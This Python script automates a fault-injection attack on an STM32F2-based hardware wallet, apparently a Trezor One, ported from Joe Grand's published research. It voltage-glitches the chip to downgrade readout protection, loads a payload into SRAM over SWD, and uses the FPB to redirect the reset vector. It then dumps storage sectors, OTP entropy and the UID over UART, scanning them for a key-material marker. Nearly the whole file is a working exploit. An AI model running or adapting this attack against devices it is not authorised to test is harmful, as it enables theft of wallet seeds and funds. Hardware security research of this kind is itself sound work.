#!/usr/bin/env python
"""fpb_jg_dump.py - Joe Grand's STM32F2 FPB flash-dump, ported to OUR rig.

Faithful port of github.com/joegrand/stm32-fault-injection notebook 3b (the real
Trezor One method) to the CW-Lite + VCAP-rise anchor + ST-Link, using HIS proven
payload_f2.bin. The flash data comes out over the PAYLOAD's OWN USART1 (PA9/PA10),
so the dead BOOT1 / ST-bootloader problem is irrelevant, and the flash read is done
by CPU code with the DEBUGGER CLOSED (which is why it doesn't hardfault like our
earlier SWD/stub attempts).

Flow:
  1. Downgrade glitch (our proven VCAP-anchor, por frame, lp) -> RDP1 (SWD opens).
  2. SWD: write payload_f2.bin to SRAM 0x20000000; verify.
  3. SWD: SYSRESETREQ with BOOT0 HIGH -> SRAM-boot runs payload _stage1, which ARMS
     THE FPB (remaps the reset vector to _stage2). Verify FP_CTRL enabled. (warm
     reset keeps the glitched RDP1; FPB + SRAM survive it.)
  4. RELEASE the debugger fully (close swd + usb-reset ST-Link) so flash reads are
     permitted.
  5. BOOT0 LOW + NRST pulse (tio4) -> flash-boot -> FPB redirects reset PC into
     _stage2 (runs in flash-boot context) -> USART command loop.
  6. UART: 0x55 autobaud -> greeting; then CMD_READCRC (0x04) to dump storage/OTP/UID.

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
"""
import os, sys, time, struct, gc, glob, fcntl, zlib
import chipwhisperer as cw
import serial, swd
from serialfind import find_ftdi

HERE=os.path.dirname(os.path.abspath(__file__))
PAYLOAD=os.path.join(HERE,'bin','payload_f2.bin')
SRAM=0x20000000; OPTCR=0x40023C14; FP_CTRL=0xE0002000
EXT_MIN=int(os.environ.get('EXT_MIN','19200')); EXT_MAX=int(os.environ.get('EXT_MAX','19450'))
REPEAT=int(os.environ.get('REPEAT','11')); OFF_MS=float(os.environ.get('OFF_MS','200'))
MAXSHOTS=int(os.environ.get('MAXSHOTS','6000')); NRST='tio4'
CMD_READCRC=0x04

# storage sectors + OTP entropy block3 + UID (Joe Grand's F2 notebook targets)
REGIONS=[('storage_s2',0x08008000,0x4000),
         ('storage_s3',0x0800C000,0x4000),
         ('otp',        0x1FFF7860,32),
         ('uid',        0x1FFF7A10,12)]

def usbreset_stlink():
    RST=(ord('U')<<8)|20
    for d in glob.glob('/sys/bus/usb/devices/*'):
        try:
            if open(d+'/idVendor').read().strip()=='0483' and open(d+'/idProduct').read().strip()=='3748':
                bb=int(open(d+'/busnum').read()); n=int(open(d+'/devnum').read())
                fd=os.open(f'/dev/bus/usb/{bb:03d}/{n:03d}',os.O_WRONLY); fcntl.ioctl(fd,RST,0); os.close(fd); return
        except OSError: pass

_dev=None
def swd_try():
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); time.sleep(0.03)
    try: _dev=swd.Swd(); return _dev
    except Exception: _dev=None; return None
def swd_open(tries=12):
    for i in range(tries):
        if swd_try() is not None: return _dev
        if i in (5,9): usbreset_stlink(); time.sleep(1.0)
        else: time.sleep(0.3)
    raise SystemExit('SWD down')
def swd_release():
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); usbreset_stlink(); time.sleep(1.3)   # fully detach the DP
def rdp_of(): return (_dev.get_mem32(OPTCR)>>8)&0xff
def sysreset():
    _dev.set_mem32(0xE000EDFC,0); _dev.set_mem32(0xE000EDF0,0xA05F0000); _dev.set_mem32(0xE000ED0C,0x05FA0004)
def rdreg(n):
    _dev.set_mem32(0xE000EDF4,n)
    for _ in range(60):
        if _dev.get_mem32(0xE000EDF0)&(1<<16): break
        time.sleep(0.002)
    return _dev.get_mem32(0xE000EDF8)

def land_rdp1(scope):
    g=scope.glitch
    for shot in range(1,MAXSHOTS+1):
        ext=EXT_MIN+((shot-1)%(EXT_MAX-EXT_MIN+1))
        setattr(scope.io,NRST,'high_z'); scope.io.target_pwr=False; time.sleep(OFF_MS/1000.)
        g.ext_offset=ext; scope.arm(); scope.io.target_pwr=True
        try: scope.capture()
        except Exception: pass
        time.sleep(0.03)
        rdp=None
        if swd_try() is not None:
            try: rdp=rdp_of()
            except Exception: rdp=None
        if rdp==0xff:
            print(f'[+] RDP1 LANDED shot#{shot} ext={ext} ({ext/100:.2f}us)',flush=True); return
        if shot%50==0: print(f'    ...{shot} shots',flush=True)
    raise SystemExit('did not land RDP1')

# ---- UART command protocol (payload stage2) ----
def ser_open():
    return serial.Serial(find_ftdi(),115200,bytesize=8,parity='E',stopbits=1,timeout=1.0)
def read_crc(ser, addr, length):
    cmd=bytes([CMD_READCRC])+struct.pack('<I',addr)+struct.pack('<I',length)
    ser.reset_input_buffer(); ser.write(cmd); ser.flush()
    echo=ser.read(8)
    if len(echo)!=8: raise AssertionError(f'echo {len(echo)}')
    ra,rl=struct.unpack('<I',echo[0:4])[0],struct.unpack('<I',echo[4:8])[0]
    if ra!=addr or rl!=length: raise AssertionError(f'echo mismatch {ra:#x}/{rl:#x}')
    data=ser.read(length)
    if len(data)!=length: raise AssertionError(f'data {len(data)}')
    rc=ser.read(4)
    if len(rc)!=4: raise AssertionError('crc short')
    if struct.unpack('<I',rc)[0]!=zlib.crc32(data): raise AssertionError('crc mismatch')
    return data
def read_retry(ser, addr, size, timeout=10):
    t0=time.monotonic()
    while True:
        try: return read_crc(ser,addr,size)
        except AssertionError:
            if time.monotonic()-t0>timeout: raise TimeoutError(f'read {addr:#x}')
            time.sleep(0.01)
def read_data(ser, addr, length, block=256):
    out=bytearray()
    off=0
    while off<length:
        c=min(block,length-off); out+=read_retry(ser,addr+off,c); off+=c
    return bytes(out)

def main():
    payload=open(PAYLOAD,'rb').read()
    print(f'[+] payload_f2.bin {len(payload)}B  regions: '+', '.join(f'{n}@{a:#x}' for n,a,l in REGIONS),flush=True)
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

    # (1) downgrade glitch -> RDP1
    print('[.] (1) downgrade glitch -> RDP1 ...',flush=True)
    land_rdp1(scope)
    # (2) load payload to SRAM via SWD
    for i in range(0,len(payload),4):
        _dev.set_mem32(SRAM+i, struct.unpack('<I', payload[i:i+4].ljust(4,b'\0'))[0])
    # verify
    rb=b''.join(struct.pack('<I',_dev.get_mem32(SRAM+i)) for i in range(0,len(payload),4))[:len(payload)]
    print(f'[+] (2) payload loaded @0x20000000  verify={"OK" if rb==payload else "MISMATCH"}',flush=True)
    if rb!=payload: print('[!] payload verify failed'); return
    # (3) SYSRESETREQ with BOOT0 high -> SRAM-boot runs _stage1 -> arms FPB
    scope.io.tio1=True; time.sleep(0.01)
    sysreset(); swd_open(); time.sleep(0.1)
    fpc=_dev.get_mem32(FP_CTRL); rdp=rdp_of()
    print(f'[+] (3) stage1 ran: FP_CTRL=0x{fpc:08x} (EN={fpc&1})  RDP=0x{rdp:02x}',flush=True)
    if not (fpc&1 and rdp==0xff):
        print('[!] FPB not armed / RDP lost - abort'); return
    # (4) The FPB FlashPatch remap is SUPPRESSED while the core is in debug (DEBUGEN=1).
    #     Clear DEBUGEN + any vector catch, THEN fully detach the DP, so the flash-boot
    #     reset-vector fetch is actually remapped into stage2 (Joe Grand runs debugger-closed).
    _dev.set_mem32(0xE000EDFC,0)             # DEMCR = 0 (no vector catch)
    _dev.set_mem32(0xE000EDF0,0xA05F0000)    # DHCSR: clear C_DEBUGEN (+ C_HALT) with DBGKEY
    time.sleep(0.02)
    print('[.] (4) cleared DEBUGEN; releasing debugger (DP detach) ...',flush=True)
    swd_release()
    # (5) BOOT0 LOW + NRST -> flash-boot -> FPB redirect -> stage2 -> UART
    print('[.] (5) flash-boot into stage2 (BOOT0 low + NRST) ...',flush=True)
    scope.io.tio1=False; time.sleep(0.02)
    setattr(scope.io,NRST,'gpio_low'); time.sleep(0.05); setattr(scope.io,NRST,'high_z'); time.sleep(0.3)
    ser=ser_open()
    greet=b''
    for _ in range(12):
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.08)
        greet=ser.read(64)
        if b'stage 2' in greet: break
    print(f'[+] stage2 greeting: {greet!r}',flush=True)
    if b'stage 2' not in greet:
        print(f'[!] stage2 did not greet (last {greet!r}). BOOT0 low=safe; inspect.',flush=True)
        scope.io.tio1=True; return
    # (6) dump the target regions over UART
    os.makedirs(os.path.join(HERE,'dumps'),exist_ok=True)
    for name,addr,length in REGIONS:
        try:
            data=read_data(ser,addr,length)
            if name=='uid':
                data=b''.join(reversed([data[i:i+4] for i in range(0,12,4)]))  # Trezor One reversal
            fp=os.path.join(HERE,'dumps',f'jg_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
            nonff=sum(1 for b in data if b!=0xFF)
            mk=data.find(b'\x02\x00\x3c\x00')
            print(f'[+] {name} @0x{addr:08x} {length}B non-FF={nonff} -> {fp}'
                  + (f'  KEYMAT marker 02 00 3C 00 @+0x{mk:x}!' if mk>=0 else ''),flush=True)
        except Exception as e:
            print(f'[!] {name} @0x{addr:08x} failed: {e}',flush=True)
    scope.io.tio1=True
    print('[.] done. (BOOT0 restored high.)',flush=True)

if __name__=='__main__':
    main()
